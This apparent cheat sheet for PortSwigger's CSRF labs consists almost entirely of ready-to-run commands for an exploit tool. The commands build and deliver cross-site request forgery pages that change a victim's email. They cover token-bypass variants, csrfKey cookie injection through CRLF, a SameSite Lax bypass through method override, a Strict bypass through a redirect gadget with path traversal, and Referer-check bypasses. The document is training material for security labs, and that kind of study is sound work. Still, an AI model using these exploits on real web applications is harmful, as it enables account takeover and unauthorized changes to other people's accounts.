# CSRF

Resend the sensitive request (e.g. change-email) in Burp Repeater, see which defence guards
it, and follow that section. Each module publishes to the exploit server and delivers to the
victim; the lab solves itself on delivery (`--no-deliver` only stores). Every flag is spelled
out at its PortSwigger-lab default below; edit each that differs on the target.

```
request carries a csrf token  → (1) token
only works same-site          → (2) samesite
checked against Referer       → (3) referer
```

## (1) token

Probe the token in Repeater, then pick the line that matches:

```
# dropping the csrf param is still accepted
python -m lib.csrf.form <lab-url> <exploit-url> --action /my-account/change-email --field email=attacker@evil-user.net
# POST→GET drops the token check
python -m lib.csrf.form <lab-url> <exploit-url> --action /my-account/change-email --field email=attacker@evil-user.net --method GET
# token not tied to session: log in, paste a valid token read from your own /my-account
python -m lib.csrf.form <lab-url> <exploit-url> --action /my-account/change-email --field email=attacker@evil-user.net --token-name csrf --token-value <valid-token>
# token tied to a non-session cookie: paste a valid token + its csrfKey, set on the victim via CRLF injection
python -m lib.csrf.form <lab-url> <exploit-url> --action /my-account/change-email --field email=attacker@evil-user.net --token-name csrf --token-value <valid-token> --inject-name csrfKey --inject-value <valid-csrfKey> --inject-path /?search=test
# token only checked against the csrf cookie (duplicated in cookie)
python -m lib.csrf.form <lab-url> <exploit-url> --action /my-account/change-email --field email=attacker@evil-user.net --token-name csrf --token-value fake --inject-name csrf --inject-value fake --inject-path /?search=test
```

## (2) samesite

Read the session cookie's `SameSite` attribute:

```
# Lax: a GET is accepted via _method=POST
python -m lib.csrf.method_override <lab-url> <exploit-url> --action /my-account/change-email --field email=attacker@evil-user.net
# Strict: reach the request through an on-site redirect gadget, path-traversing back to root
python -m lib.csrf.client_redirect <lab-url> <exploit-url> --action /my-account/change-email --field email=attacker@evil-user.net --field submit=1 --redirect /post/comment/confirmation --redirect-param postId --traversal 1/../..
```

## (3) referer

Strip / tamper the `Referer` in Repeater:

```
# accepted when Referer is absent
python -m lib.csrf.form <lab-url> <exploit-url> --action /my-account/change-email --field email=attacker@evil-user.net --referrer no-referrer
# accepted if Referer merely contains the domain (pushState puts the lab host in it)
python -m lib.csrf.form <lab-url> <exploit-url> --action /my-account/change-email --field email=attacker@evil-user.net --referrer unsafe-url --prefix '<script>history.pushState("", "", "/?<lab-host>")</script>'
```
